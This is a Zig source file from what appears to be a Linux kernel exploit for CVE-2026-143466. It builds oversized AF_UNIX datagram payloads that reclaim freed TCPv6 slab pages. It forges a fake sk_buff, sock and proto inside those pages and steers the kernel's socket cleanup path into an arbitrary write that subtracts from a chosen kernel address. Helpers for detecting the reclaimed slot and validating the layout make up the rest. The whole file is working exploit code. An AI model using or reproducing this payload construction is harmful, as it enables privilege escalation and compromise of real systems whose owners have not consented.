//! DGRAM payload construction for CVE-2026-143466.
//!
//! A 48768-byte AF_UNIX SOCK_DGRAM is split by `unix_dgram_sendmsg` into a
//! 16000-byte linear head (order-2 page) and a 32768-byte frag payload
//! (order-3 = 32 KiB page, same order as the freed TCPv6 slab).  Page offset
//! `O` of that frag page carries `payload[16000 + O]`, so after the 300
//! parents are closed the first order-3 page allocations on the pinned CPU
//! reclaim the freed TCPv6 slabs with fully attacker-controlled 32 KiB pages.
//!
//! Geometry inside the reclaimed slab page (`B` = page base, 0xa40 stride):
//!   slot j sk    : B + j*0xa40 (struct tcp6_sock is 0xa00, 0x40 slab pad)
//!   slot j pinfo : B + j*0xa40 + 0x980
//!   pktoptions   : pinfo + 0x50 (xchg'd by inet6_cleanup_sock, kfree_skb'd)
//!   rxpmtu       : pinfo + 0x58 (also kfree_skb'd; must stay 0)
//!   opt          : pinfo + 0x18 (txopt_put'd if non-NULL; must stay 0)
//!   marker       : pinfo + 0x68 (inet6_cork padding, cleanup never reads it)
//!
//! Write payload: all 12 slots get pktoptions = B + FAKE_SKB_OFF.  That fake
//! sk_buff reaches `sk_skb_reason_drop(NULL, skb, 2)` -> `__kfree_skb` ->
//! `skb->destructor(sock_rfree)` without any fault and returns through the
//! fclone=1 / fclone-refcount=2 branch:
//!
//!   sock_rfree: atomic_sub(truesize, sk+0xc0)   (harmless, inside the page)
//!     -> sk_mem_uncharge(sk, truesize)
//!        since prot->memory_allocated != 0:
//!          sk_forward_alloc += truesize
//!          reclaimable = truesize >= 0x1000
//!          __sk_mem_reduce_allocated(sk, truesize >> 12)
//!            this_cpu_sub(*prot->per_cpu_fw_alloc, pages)
//!              prot->per_cpu_fw_alloc = target - pcoff  ->  *target -= pages
//!     and since the new 32-bit value is 0 or -1 (> -256) the
//!     `sysctl_mem_pcpu_rsv` batching branch is not taken.
//!
//! `amt` = pages, so truesize = amt << 12 (must stay a positive i32).

const std = @import("std");
const target = @import("target.zig");

fn put64Page(b: *[target.DGRAM_LEN]u8, page_off: usize, v: u64) void {
    std.mem.writeInt(u64, b[target.DGRAM_LINEAR_LEN + page_off ..][0..8], v, .little);
}
fn put32Page(b: *[target.DGRAM_LEN]u8, page_off: usize, v: u32) void {
    std.mem.writeInt(u32, b[target.DGRAM_LINEAR_LEN + page_off ..][0..4], v, .little);
}
pub fn readU64(b: []const u8, page_off: usize) u64 {
    return std.mem.readInt(u64, b[target.DGRAM_LINEAR_LEN + page_off ..][0..8], .little);
}
pub fn readU32(b: []const u8, page_off: usize) u32 {
    return std.mem.readInt(u32, b[target.DGRAM_LINEAR_LEN + page_off ..][0..4], .little);
}

pub fn pinfoOffset(slot: u64) usize {
    return @intCast(slot * target.TCP6_OBJECT_BYTES + target.PINET6_OFFSET);
}

pub const BuildError = error{InvalidSpec};

/// Phase-1 payload: every pinfo field is 0 (safe close) and the marker at
/// pinfo+0x68 is set for all 12 slots so the u6 probe identifies a hit slot.
pub fn buildDetectPayload(buf: *[target.DGRAM_LEN]u8) BuildError!void {
    @memset(buf, 0);
    var j: u64 = 0;
    while (j < target.OBJECTS_PER_SLAB) : (j += 1) {
        const page_off = pinfoOffset(j) + target.PINFO_MARK;
        if (page_off + 8 > target.DGRAM_FRAG_LEN) return error.InvalidSpec;
        put64Page(buf, page_off, target.MARK_MAGIC);
    }
}

pub const WriteSpec = struct {
    /// Page base of the reclaimed 32 KiB slab page, absolute kernel address.
    page_base: u64,
    slide: u64,
    /// `__per_cpu_offset[cpu]` for the CPU that runs the close.
    pcoff: u64,
    /// Absolute kernel address of the 32-bit word to subtract from.
    addr: u64,
    /// Number of pages to subtract (truesize = pages << 12).
    amt: u32,
};

pub fn buildWritePayload(buf: *[target.DGRAM_LEN]u8, w: WriteSpec) BuildError!void {
    if (w.amt == 0 or w.amt > 0x7ffff) return error.InvalidSpec; // truesize must stay < 2^31
    if ((w.page_base & 0x7fff) != 0) return error.InvalidSpec;
    if (w.slide >= target.SLIDE_MAX) return error.InvalidSpec;
    const dtor = target.LINK_SOCK_RFREE +% w.slide;
    if (dtor < target.LINK_SOCK_RFREE) return error.InvalidSpec;

    @memset(buf, 0);

    const f = target.FAKE_SKB_OFF;
    const s = target.FAKE_SK_OFF;
    const p = target.FAKE_PROT_OFF;

    // ---- fake sk_buff ----
    put64Page(buf, f + target.SKB_SK, w.page_base + s);
    // SKB_REFS (+0x58) = 0
    put64Page(buf, f + target.SKB_DESTRUCTOR, dtor);
    // SKB_NFCT (+0x68) = 0
    // SKB_ACTIVE_EXT (+0x7f) = 0
    put64Page(buf, f + target.SKB_HEAD, 0); // head == NULL -> skip skb_release_data
    put32Page(buf, f + target.SKB_END, 0);
    buf[target.DGRAM_LINEAR_LEN + f + target.SKB_FCLONE] = 1 << 2; // fclone = 1
    put32Page(buf, f + target.SKB_TRUESIZE, w.amt << 12);
    put32Page(buf, f + target.SKB_USERS, 1);
    put32Page(buf, f + target.SKB_FCLONE_CNT, 2); // 2 -> 1, return without free

    // ---- fake struct sock ----
    put64Page(buf, s + target.SK_PROT, w.page_base + p);
    // SK_RMEM_ALLOC (+0xc0) is the harmless atomic_sub scratch
    // SK_MEMCG (+0x128) = 0, SK_RESERVED_MEM (+0x160) = 0,
    // SK_FORWARD_ALLOC (+0x164) = 0

    // ---- fake struct proto ----
    put64Page(buf, p + target.PROT_MEMORY_ALLOCATED, w.page_base + target.FAKE_ATOMIC_OFF);
    // kernel computes per_cpu_ptr = TPIDR_EL1 + this; u64 wrap keeps it exact
    // for any __per_cpu_offset magnitude.
    put64Page(buf, p + target.PROT_PER_CPU_FW_ALLOC, w.addr -% w.pcoff);
    // PROT_MEMORY_PRESSURE (+0x118) = 0

    // ---- all slots: point pktoptions at the fake skb ----
    var j: u64 = 0;
    while (j < target.OBJECTS_PER_SLAB) : (j += 1) {
        const page_off = pinfoOffset(j) + target.PINFO_PKTOPTIONS;
        if (page_off + 8 > target.DGRAM_FRAG_LEN) return error.InvalidSpec;
        put64Page(buf, page_off, w.page_base + f);
    }
}

/// Validate a candidate `np` (pinet6 pointer) against the 12-slot geometry.
/// Returns the slot index when `np` looks like `B + j*0xa40 + 0x980`.
pub fn slotOf(np: u64) ?u64 {
    const in_page = np & 0x7fff;
    if (in_page < target.PINET6_OFFSET) return null;
    const d = in_page - target.PINET6_OFFSET;
    if (d % target.TCP6_OBJECT_BYTES != 0) return null;
    const j = d / target.TCP6_OBJECT_BYTES;
    if (j >= target.OBJECTS_PER_SLAB) return null;
    return j;
}

/// Check that no fake object intersects any slot's ipv6_pinfo field region.
pub fn layoutOk() bool {
    const end_skb = target.FAKE_SKB_OFF + target.SKB_FAKE_SIZE;
    const end_sk = target.FAKE_SK_OFF + 0x170;
    const end_prot = target.FAKE_PROT_OFF + 0x120;
    const atomic_end = target.FAKE_ATOMIC_OFF + 8;
    if (end_skb > target.DGRAM_FRAG_LEN or end_sk > target.DGRAM_FRAG_LEN or end_prot > target.DGRAM_FRAG_LEN or atomic_end > target.DGRAM_FRAG_LEN) return false;
    // all fake objects must sit below the first ipv6_pinfo (0x980)
    const max_end = @max(@max(end_skb, end_sk), @max(end_prot, atomic_end));
    if (max_end > target.PINET6_OFFSET) return false;
    // and the last slot's ipv6_pinfo must fit inside the 32 KiB page
    if (pinfoOffset(target.OBJECTS_PER_SLAB - 1) + 0x80 > target.DGRAM_FRAG_LEN) return false;
    // and must not overlap each other
    const ranges = [_][2]usize{
        .{ target.FAKE_SKB_OFF, end_skb },
        .{ target.FAKE_SK_OFF, end_sk },
        .{ target.FAKE_PROT_OFF, end_prot },
        .{ target.FAKE_ATOMIC_OFF, atomic_end },
    };
    var i: usize = 0;
    while (i < ranges.len) : (i += 1) {
        var k: usize = i + 1;
        while (k < ranges.len) : (k += 1) {
            if (ranges[i][0] < ranges[k][1] and ranges[k][0] < ranges[i][1]) return false;
        }
    }
    return true;
}
